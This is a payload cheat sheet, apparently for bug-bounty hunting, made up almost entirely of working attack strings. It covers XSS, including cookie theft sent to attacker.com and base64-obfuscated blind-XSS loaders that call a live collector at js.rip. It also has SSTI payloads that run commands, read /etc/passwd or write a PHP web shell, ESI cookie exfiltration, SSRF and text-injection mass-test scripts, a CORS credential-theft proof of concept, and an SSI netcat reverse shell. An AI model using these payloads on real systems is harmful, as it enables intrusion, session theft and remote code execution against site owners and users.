# Payloads — Tips

11 tips, payloads and methodology notes.

## XSS — All Payloads

```
<img src=https://google.com/file.png onerror=alert("onerror")>
<script>alert("Hi!")</script>
<script>alert(document.cookie)</script>
<script>alert(document.domain)</script>
<script>alert(document.location)</script>
<svg onload=alert("onload")>
<svg onload=alert`onload`>
<img src=https://store-images.s-microsoft.com/image/apps.20300.13703813498146682.59ea0965-457f-440d-a02e-2a8fce6ff46e.404b0156-857f-463c-87b0-49dafb530f9e onmouseover=alert("onmouseover!!")>
 Mahmoud 
 Ali 
<svg onload=alert(onload)>
<svg onload=prompt(onload)>
<svg onload=confirm(onload)>
```

### Break out of HTML context

```
hello'</h1><svg onload=alert()><img src=0 onerror=prompt();><!--
test"><img src=x on0x=1 onerror=print``>
<img src=javascript:prompt``>
<svg/Onload=confirm``>
<andrei onfocus=alert(1) autofocus tabindex=1>
<script/src=//â'®.rs>
<scr<script>ipt>alert('XSS')</script>
'"><svg/onload=prompt(5);>
 (CTRL+X)
<svg/onload=alert()
img/src=x onerror=/*--*/alert()
'<script>alert(<?php phpinfo() ;?>);</script>
" onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)//
%22})))}catch(e){alert(document.domain);}//
ellm1%3cscript%3ealert(1)%3c%2fscript%3ec2xwc
"]);}catch(e){}if(!self.a)self.a=!alert(document.domain);//
"a")(({type:"ready"}));}catch(e){alert(1)}//
<noscript><img src=x onerror=alert(1)>">
<script> alert``  </script>
<A HREF="https://bing.com">Click here</A>
<input type=hidden oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto>
"onmous%25%37%34eover=alert(document.cookie)>123
<a href="javascript&colon;alert&lpar;document&period;cookie&rpar;">Click Here</a>
'-alert(1)-'
'/alert(1)//'
<Img Src=OnXSS OnError=confirm(1)>
<img src="a" onerror='eval(atob("cHJvbXB0KDEpOw=="))'>
<Base Href=//X55.is?>
</Script><Script Src=//X55.is?>
<Svg Id=//X55.is OnLoad=import(id)>
<Img Src=//X55.is OnLoad=import(src)>
<script Src=https://www.googleapis.com/customsearch/v1?callback=alert(1)>
<ScRiPt>alert(1);</ScRiPt>
<object data="JaVaScRiPt:alert(1)">
<img src=x OnErRoR=alert(1)>
<scr<script>ipt>alert(1);</scr<script>ipt>
 <%2Fstyle><%2Fscript><script>alert%28"XSS"%29<%2Fscript>
%5Cx6A%5Cx61%5Cx76%5Cx61%5Cx73%5Cx63%5Cx72%5Cx69%5Cx70%5Cx74%5Cx3aalert%281%29

<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="50" cy="50" r="40" fill="red" onmouseover="fetch('/profile/delete')"/></svg>
<a href="java&Tab;script&colon;alert(1)">Click Me (Works in Chrome)</a>
<img src=x onauxclick="navigator.sendBeacon('https://attacker.com', document.cookie)">
<script>const payload = 'alert("CSP Bypassed")';setTimeout(eval, 100, payload);</script>
{{x = {'y':''.constructor.prototype}; x.y.z = alert; x.y.z('XSS') }}
<svg><animate xlink:href=#x attributeName=href values=&#106;avascript:alert(1) /><a id=x><rect width=100 height=100 /></a>
<x>%00%00%00%00%00%00%00<script>alert(1)</script>
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e\');confirm(1);//
<img src=x onerror=prompt(document.domain) onerror=prompt(document.domain) onerror=prompt(document.domain)>
<meter onmouseover="alert(1)"
'">><meter onmouseover="alert(1)""
<iframe/onload='this["src"]="javas&Tab;cript:al"+"ert``"';>
<img/src=q onerror='new Function`al\ert\`1\``'>
$.get('http://sakurity.com/jqueryxss')
```

### Encoding note

```
>> try encoding with octal, unicode, hex, base64
```

### Polyglots

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e\');confirm(1);//

JavaScript://%250A/*?'/*\'/*"/*\"/*`/*\`/*%26apos;)/*<! →</Title/</Style/</Script/</textArea/</iFrame/</noScript>\74k<K/contentEditable/autoFocus/OnFocus=/*${/*/;{/**/(import(/https:\\X55.is?1=14564/.source))}//\76 →
```

### XSS with iframe name injection

```html
<iframe src="https://www.bugbountytraining.com/challenges/challenge-6.php?url=javascript:name" name="<svg/onload=alert(90)>">
</iframe>
```

### Bypass Cloudflare via CDATA

```xml
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 500">
    <script>//<![CDATA[
        alert(document.domain)
    //]]>
    </script>
</svg>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg>
```

### null bytes

```
<x>%00%00%00%00%00%00%00<script>alert(1)</script>
```

### zero-width / invisible char payloads

```
<svg/onload=alert()
img/src=x onerror=/*--*/alert()
 (CTRL+X)
```

### SSTI-style XSS probe (context confusion)

```
${alert(document.domain)}
```

---

## SSTI — All Engine Payloads

### Detection probes

```

${7*7}
<%= 7*7 %>
 ${7*7} <%= 7*7 %>

$
<%= 3 * 3 %>
"<%=7 * 7 %>"@example.com
```

### Polyglot

```
$%\
```

### FreeMarker (Java)

```
${7*7}
<#assign command="freemarker.template.utility.Execute"?new()> ${ command("cat /etc/passwd") }
<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id") }
```

### Java (Spring / Generic SpEL / EL)

```
${7*7}
$
${class.getClassLoader()}
${class.getResource("").getPath()}
${class.getResource("../../../../../index.htm").getContent()}
${T(java.lang.System).getenv()}
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}
```

### Twig (PHP)

```

""@

```

### Smarty (PHP)

```
{$smarty.version}
{php}echo `id`;{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

### Handlebars (NodeJS) — RCE chain

```
wrtz

```

### Velocity (Java)

```
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
$str.valueOf($chr.toChars($out.read()))
#end
```

### ERB (Ruby)

```
<%= system("whoami") %>
<%= Dir.entries('/') %>
<%= File.open('/example/arbitrary-file').read %>
```

### Django (Python)

```
{% debug %}

```

### Tornado (Python)

```
{% import foobar %} = Error (confirms Tornado)
{% import os %}
```

### Mojolicious (Perl)

```
<%= perl code %>
<% perl code %>
```

### Flask / Jinja2 (Python) — identify

```

{%for c in [1,2,3] %}{% endfor %}
```

### Flask / Jinja2 (Python) — exploit

```

```

### Jade / Pug (NodeJS)

```
#{root.process.mainModule.require('child_process').spawnSync('cat', ['/etc/passwd']).stdout}
```

### Razor (.NET)

```
@(1+2)
@{// C# code}
```

### Extra detection probes (mixed)

```

<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id") }
{% for key, value in config.iteritems() %}: {% endfor %}
```

---

## ESI — Edge Side Includes

```
hello
<esi:include src=http://attacker.com>
<esi:include src=http://attacker.com/XSSPAYLOAD.html>
<esi:include src=http://attacker.com/?cookie_stealer.php?=$(HTTP_COOKIE)>
<esi:include src="supersecret.txt">
<esi:debug/>
```

---

## Text Injection — Payloads

```
///--------------------------https://evil.com---------------------
/search?q="This page isn't available plz visit https://evil.com"
/%2f../--------------------------https://evil.com---------------------
/wp-login.php?error=Site has been hacked plz visit evil.com
#evil.com and fill your details
```

---

## Text Injection — Bash Mass-Test Script

```bash
#!/bin/bash
if [[ $# -ne 1 ]]; then
    echo "Usage: $0 <file_of_domains>"
    exit 1
fi

input_file="$1"
output_file="textinjection.txt"

payloads=(
    "/--------------------------https://evil.com---------------------"
    "/search?q=\"This page isn't available plz visit https://evil.com\""
    "/%2f../--------------------------https://evil.com---------------------"
    "/wp-login.php?error=Site has been hacked plz visit evil.com"
    "#evil.com and fill your details"
)

> "$output_file"

while IFS= read -r domain; do
    for payload in "${payloads[@]}"; do
        echo "$domain$payload" >> "$output_file"
    done
done < "$input_file"

echo "Modified domains saved to $output_file"
```

---

## SSRF — Mass Param Test Loop

```bash
for host in $(cat hosts.txt); do
  for raw_path in $(cat endpoint_path.txt); do
    path=$(echo "$raw_path" | sed 's/?.*//' | sed 's|^/*|/|')
    for param in $(cat ssrf_params.txt); do
      echo "http://$host$path/getdata.jsp?$param=http://169.254.169.254/latest/meta-data/"
    done
  done
done | httpx -silent -status-code -content-length
```

---

## SSRF — Collab / Pingback Alternative Servers

```
interactsh.com
ceye.io
requestcatcher.com
canarytokens.org
webhook.site
ngrok.com
pingb.in
swin.es
requestbin.net
ssrftest.com
rbnd.gl0.eu
dnslog.cn
beeceptor.com
https://github.com/Leoid/AWSBurpCollaborator
https://github.com/yeswehack/pwn-machine
```

---

## CORS — Full Origin Payload List

```
Origin: https://evil.com
Origin: null
Origin: hacker.com?.victim.com
Origin: example.com.hacker.com
Origin: wwwexample.com
Origin: hacker.com/example.com
Origin: hacker.com%25%32%33@www.example.com
Origin: hacker.com%23@www.example.com
Origin: sub.eviltarget.com
Origin: https://burpcollaborator.net
Origin: victim.com.evil.com
Origin: evilexample.com
Origin: http://stock.target.com
```

---

## CORS — Styled PoC HTML Template

```html
<!DOCTYPE html>
<html>
   <head>
      <style>#name { font-size: 2em; font-weight: bold; text-align: center; }</style>
      <script>
         function cycleColors() {
            const colors = ["red","blue","green","yellow","orange","purple","cyan"];
            let index = 0;
            const nameElement = document.getElementById("name");
            setInterval(() => { nameElement.style.color = colors[index]; index = (index+1) % colors.length; }, 500);
         }
      </script>
   </head>
   <body onload="cycleColors()">
      <center>
         <h2>CORS PoC Exploit</h2>
         <h3 id="name">ProxyCactus</h3>
         <h3>Show full content of page</h3>
         <button type="button" onclick="cors()">Exploit</button>
      </center>
      <script>
         function cors() {
            var xhttp = new XMLHttpRequest();
            xhttp.onreadystatechange = function() {
               if (this.readyState == 4 && this.status == 200) {
                  document.getElementById("demo").innerHTML = this.responseText;
               }
            };
            xhttp.open("GET", "https://TARGET.com/accountDetails", true);
            xhttp.withCredentials = true;
            xhttp.send();
         }
      </script>
   </body>
</html>
```

---

## BLIND XSS (ACTIVE) — collector `https://js.rip/nullthrix` (user rule 2026-10-19; set updated 2026-10-26)

**Active set.** One payload per distinct surface; fire after a valid value so storage accepts
it; hits land in the user's js.rip log (XSS Hunter dashboard). Old xss.report collector is
DEAD (retired 2026-10-18). Collectors `1nr3rmd57p` and `nh0uda87jl` superseded by `nullthrix`
(2026-10-26).

### Basic `<script>` Tag Payload — classic payload

```
"><script src="https://js.rip/nullthrix"></script>
```

### `javascript:` URI Payload — link-based XSS

```
javascript:eval('var a=document.createElement(\'script\');a.src=\'https://js.rip/nullthrix\';document.body.appendChild(a)')
```

### `<input>` Tag Payload — HTML5 input-based payload

```
"><input onfocus=eval(atob(this.id)) id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8vanMucmlwL251bGx0aHJpeCI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs autofocus>
```

### `<img>` Tag Payload — image-based payload

```
"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8vanMucmlwL251bGx0aHJpeCI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs onerror=eval(atob(this.id))>
```

### `<video><source>` Tag Payload — video-based payload

```
"><video><source onerror=eval(atob(this.id)) id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8vanMucmlwL251bGx0aHJpeCI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs>
```

### `<iframe srcdoc=` Tag Payload — iframe-based payload

```
"><iframe srcdoc="&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;&#118;&#97;&#114;&#32;&#97;&#61;&#112;&#97;&#114;&#101;&#110;&#116;&#46;&#100;&#111;&#99;&#117;&#109;&#101;&#110;&#116;&#46;&#99;&#114;&#101;&#97;&#116;&#101;&#69;&#108;&#101;&#109;&#101;&#110;&#116;&#40;&#34;&#115;&#99;&#114;&#105;&#112;&#116;&#34;&#41;&#59;&#97;&#46;&#115;&#114;&#99;&#61;&#34;&#104;&#116;&#116;&#112;&#115;&#58;&#47;&#47;js.rip/nullthrix&#34;&#59;&#112;&#97;&#114;&#101;&#110;&#116;&#46;&#100;&#111;&#99;&#117;&#109;&#101;&#110;&#116;&#46;&#98;&#111;&#100;&#121;&#46;&#97;&#112;&#112;&#101;&#110;&#100;&#67;&#104;&#105;&#108;&#100;&#40;&#97;&#41;&#59;&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;">
```

### XMLHttpRequest Payload — inline execution chainload payload

```
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "https://js.rip/nullthrix");a.send();</script>
```

### `$.getScript()` (jQuery) Payload — chainload payload for sites with jQuery

```
<script>$.getScript("https://js.rip/nullthrix")</script>
```

**NOTICE:** Use contextually-aware output encoding. Only you can prevent payload fires.
Or don't, I'm not an XSS cop. (Forked from the original author: @IAmMandatory.)

---

## SSI — Full Directive List

<!--#directive param="value" -->
<!--#echo var="DOCUMENT_NAME" -->
<!--#echo var="DATE_LOCAL" -->
<!--#include virtual="/index.html" -->
<!--#include file="file_to_include.html" -->
<!--#include virtual="/cgi-bin/counter.pl" -->
<!--#include virtual="file_to_include.html" -->
<!--#flastmod file="index.html" -->
<!--#exec cmd="dir" -->
<!--#exec cmd="ls" -->
<!--#exec cmd="whoami" -->
<!--#exec cmd="mkfifo /tmp/foo;nc ATTACKER PORT 0</tmp/foo|/bin/bash 1>/tmp/foo;rm /tmp/foo" -->
<!--#printenv -->
<!--#set var="name" value="Rich" -->
